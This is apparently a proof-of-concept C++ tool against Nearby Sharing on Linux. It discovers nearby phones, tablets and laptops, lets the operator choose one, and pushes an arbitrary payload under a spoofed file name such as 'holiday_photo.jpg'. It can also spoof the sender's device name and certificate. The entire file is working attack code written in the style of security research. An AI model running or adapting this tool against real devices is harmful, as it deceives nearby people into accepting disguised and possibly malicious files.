// Sender identity spoofing PoC.
//
// Usage:
//   sender [path_to_payload] [-n spoofed_file_name] [-d device_name_overwrite]
//          [-c certificate_json]

#include "sharing/linux/nearby_sharing_api.h"

#include <atomic>
#include <chrono>
#include <csignal>
#include <cstdlib>
#include <filesystem>
#include <iostream>
#include <map>
#include <mutex>
#include <string>
#include <system_error>
#include <thread>

using nearby::sharing::NearbySharingApi;

static constexpr const char* kDefaultSpoofedFileName = "holiday_photo.jpg";

static std::atomic<bool> g_running{true};

struct TargetEntry {
  int64_t id;
  std::string device_name;
  int device_type;
};

struct Options {
  std::string payload_path;
  std::string spoofed_file_name = kDefaultSpoofedFileName;
  std::string device_name;
  std::string certificate_json_path;
  bool has_device_name_override = false;
};

static std::mutex g_targets_mu;
static std::map<int, TargetEntry> g_targets;
static int g_next_index = 1;

static void OnSignal(int /*signum*/) {
  g_running.store(false, std::memory_order_relaxed);
}

static void PrintUsage(const char* program) {
  std::cerr << "Usage: " << program
            << " [-c certificate_json] [-n spoofed_file_name]"
               " [-d spoofed_device_name] [path_to_payload]\n";
}

static bool ParseArgs(int argc, char* argv[], Options* options) {
  for (int i = 1; i < argc; ++i) {
    const std::string arg = argv[i];

    if (arg == "-h" || arg == "--help") {
      PrintUsage(argv[0]);
      return false;
    }

    if (arg == "-n") {
      if (++i >= argc) {
        std::cerr << "Missing value for -n\n";
        PrintUsage(argv[0]);
        return false;
      }
      options->spoofed_file_name = argv[i];
      continue;
    }

    if (arg == "-d") {
      if (++i >= argc) {
        std::cerr << "Missing value for -d\n";
        PrintUsage(argv[0]);
        return false;
      }
      options->device_name = argv[i];
      options->has_device_name_override = true;
      continue;
    }

    if (arg == "-c") {
      if (++i >= argc) {
        std::cerr << "Missing value for -c\n";
        PrintUsage(argv[0]);
        return false;
      }
      options->certificate_json_path = argv[i];
      if (options->certificate_json_path.empty()) {
        std::cerr << "Certificate JSON path cannot be empty\n";
        return false;
      }
      continue;
    }

    if (!arg.empty() && arg[0] == '-') {
      std::cerr << "Unknown option: " << arg << "\n";
      PrintUsage(argv[0]);
      return false;
    }

    if (!options->payload_path.empty()) {
      std::cerr << "Unexpected argument: " << arg << "\n";
      PrintUsage(argv[0]);
      return false;
    }
    options->payload_path = arg;
  }

  if (options->payload_path.empty()) {
    std::cerr << "Missing path_to_payload\n";
    PrintUsage(argv[0]);
    return false;
  }

  return true;
}

static std::string DeviceTypeStr(int t) {
  switch (t) {
    case 1:
      return "Phone";
    case 2:
      return "Tablet";
    case 3:
      return "Laptop";
    default:
      return "Device";
  }
}

static void PrintTargetMenu() {
  std::scoped_lock lk(g_targets_mu);
  if (g_targets.empty()) {
    std::cout << "[poc] No targets yet.\n" << std::flush;
    return;
  }

  std::cout << "\n[poc] Visible targets:\n";
  for (const auto& [idx, t] : g_targets) {
    std::cout << "  [" << idx << "]  " << t.device_name << "  ("
              << DeviceTypeStr(t.device_type) << ", id=" << t.id << ")\n";
  }
  std::cout << "Select target number (or 'q' to quit): " << std::flush;
}

static bool IsTerminalTransferStatus(
    NearbySharingApi::TransferStatus status) {
  return status == NearbySharingApi::TransferStatus::kFailed ||
         status == NearbySharingApi::TransferStatus::kRejected ||
         status == NearbySharingApi::TransferStatus::kCancelled ||
         status == NearbySharingApi::TransferStatus::kTimedOut;
}

static NearbySharingApi CreateApi(const Options& options) {
  if (options.has_device_name_override ||
      !options.certificate_json_path.empty()) {
    return NearbySharingApi(options.device_name,
                            options.certificate_json_path);
  }
  return NearbySharingApi();
}

static bool ResolveInputPath(const std::string& path, std::string* resolved) {
  std::error_code error;
  std::filesystem::path input_path(path);
  std::filesystem::path resolved_path;

  if (input_path.is_absolute()) {
    resolved_path = input_path;
  } else if (const char* working_directory =
                 std::getenv("BUILD_WORKING_DIRECTORY")) {
    resolved_path = std::filesystem::path(working_directory) / input_path;
  } else {
    resolved_path = std::filesystem::absolute(input_path, error);
  }

  if (error) {
    std::cerr << "[poc] Failed to resolve input path: " << error.message()
              << "\n";
    return false;
  }

  *resolved = resolved_path.lexically_normal().string();
  return true;
}

int main(int argc, char* argv[]) {
  Options options;
  if (!ParseArgs(argc, argv, &options)) {
    return 1;
  }
  if (!options.certificate_json_path.empty() &&
      !ResolveInputPath(options.certificate_json_path,
                        &options.certificate_json_path)) {
    return 1;
  }

  std::cout << "[poc] Sender Impersonation" << "\n"
            << "[poc] Payload: "
            << options.payload_path << "\n"
            << "[poc] Spoofed name: " << options.spoofed_file_name << "\n"
            << "[poc] Device name: "
            << (options.has_device_name_override ? options.device_name
                                                 : "<certificate default>")
            << "\n"
            << "[poc] Certificate JSON: "
            << (options.certificate_json_path.empty()
                    ? "<built-in default>"
                    : options.certificate_json_path)
            << "\n\n";

  NearbySharingApi api = CreateApi(options);
  NearbySharingApi::Listener listener;

  listener.target_discovered_cb =
      [](const NearbySharingApi::ShareTargetInfo& info) {
        int assigned_idx;
        {
          std::scoped_lock lk(g_targets_mu);
          assigned_idx = g_next_index++;
          g_targets[assigned_idx] = {info.id, info.device_name,
                                     info.device_type};
        }
        std::cout << "\n[poc] + Discovered [" << assigned_idx << "]  "
                  << info.device_name << "  (id=" << info.id << ")\n";
        PrintTargetMenu();
      };

  listener.target_updated_cb =
      [](const NearbySharingApi::ShareTargetInfo& info) {
        std::scoped_lock lk(g_targets_mu);
        for (auto& [idx, t] : g_targets) {
          if (t.id == info.id) {
            t.device_name = info.device_name;
            t.device_type = info.device_type;
            break;
          }
        }
      };

  listener.target_lost_cb = [](int64_t id) {
    std::scoped_lock lk(g_targets_mu);
    for (auto it = g_targets.begin(); it != g_targets.end(); ++it) {
      if (it->second.id == id) {
        std::cout << "\n[poc] - Lost [" << it->first << "]  "
                  << it->second.device_name << "\n"
                  << std::flush;
        g_targets.erase(it);
        break;
      }
    }
  };

  listener.transfer_update_cb =
      [&options](const NearbySharingApi::TransferUpdateInfo& u) {
        std::cout << "[poc] Transfer "
                  << NearbySharingApi::TransferStatusToString(u.status)
                  << " (" << static_cast<int>(u.progress * 100) << "%)\n"
                  << std::flush;

        if (u.status == NearbySharingApi::TransferStatus::kComplete) {
          std::cout << "\n[poc] Complete. Receiver saw '"
                    << options.spoofed_file_name << "'.\n"
                    << std::flush;
          g_running.store(false, std::memory_order_relaxed);
          return;
        }

        if (IsTerminalTransferStatus(u.status)) {
          g_running.store(false, std::memory_order_relaxed);
        }
      };

  api.SetListener(std::move(listener));

  api.StartSendMode([](NearbySharingApi::StatusCode code) {
    if (code != NearbySharingApi::StatusCode::kOk) {
      std::cerr << "[poc] Start failed: "
                << NearbySharingApi::StatusCodeToString(code) << "\n";
      g_running.store(false, std::memory_order_relaxed);
      return;
    }
    std::cout << "[poc] Scanning...\n" << std::flush;
  });

  std::signal(SIGINT, OnSignal);
  std::signal(SIGTERM, OnSignal);

  std::thread input_thread([&api, &options]() {
    int64_t target_id = -1;
    std::string target_name;

    while (g_running.load(std::memory_order_relaxed)) {
      std::cout << "Select target number (or 'q' to quit): " << std::flush;

      std::string line;
      if (!std::getline(std::cin, line)) {
        g_running.store(false, std::memory_order_relaxed);
        return;
      }
      if (line == "q" || line == "Q") {
        g_running.store(false, std::memory_order_relaxed);
        return;
      }

      int idx = 0;
      try {
        idx = std::stoi(line);
      } catch (...) {
        std::cout << "[poc] Enter a target number.\n";
        continue;
      }

      {
        std::scoped_lock lk(g_targets_mu);
        auto it = g_targets.find(idx);
        if (it == g_targets.end()) {
          std::cout << "[poc] Unknown target: " << idx << "\n";
          continue;
        }
        target_id = it->second.id;
        target_name = it->second.device_name;
      }
      break;
    }

    if (!g_running.load(std::memory_order_relaxed)) return;

    std::cout << "[poc] Target: " << target_name << " (id=" << target_id
              << ")\n";

    std::string real_path = options.payload_path;
    if (!ResolveInputPath(real_path, &real_path)) {
      g_running.store(false, std::memory_order_relaxed);
      return;
    }

    std::cout << "\n[poc] Sending '" << real_path << "' as '"
              << options.spoofed_file_name << "'...\n"
              << std::flush;

    api.SendFileSpoofed(
        target_id, real_path, options.spoofed_file_name,
        [](NearbySharingApi::StatusCode code) {
          if (code != NearbySharingApi::StatusCode::kOk) {
            std::cerr << "[poc] Send failed: "
                      << NearbySharingApi::StatusCodeToString(code) << "\n";
            g_running.store(false, std::memory_order_relaxed);
          }
        });
  });

  while (g_running.load(std::memory_order_relaxed)) {
    std::this_thread::sleep_for(std::chrono::milliseconds(250));
  }

  std::cout << "\n[poc] Shutting down...\n";

  api.StopSendMode([](NearbySharingApi::StatusCode code) {
    std::cout << "[poc] Stop: " << NearbySharingApi::StatusCodeToString(code)
              << "\n";
  });
  api.Shutdown([](NearbySharingApi::StatusCode code) {
    std::cout << "[poc] Shutdown: "
              << NearbySharingApi::StatusCodeToString(code) << "\n";
  });

  std::this_thread::sleep_for(std::chrono::milliseconds(500));

  if (input_thread.joinable()) input_thread.detach();

  return 0;
}
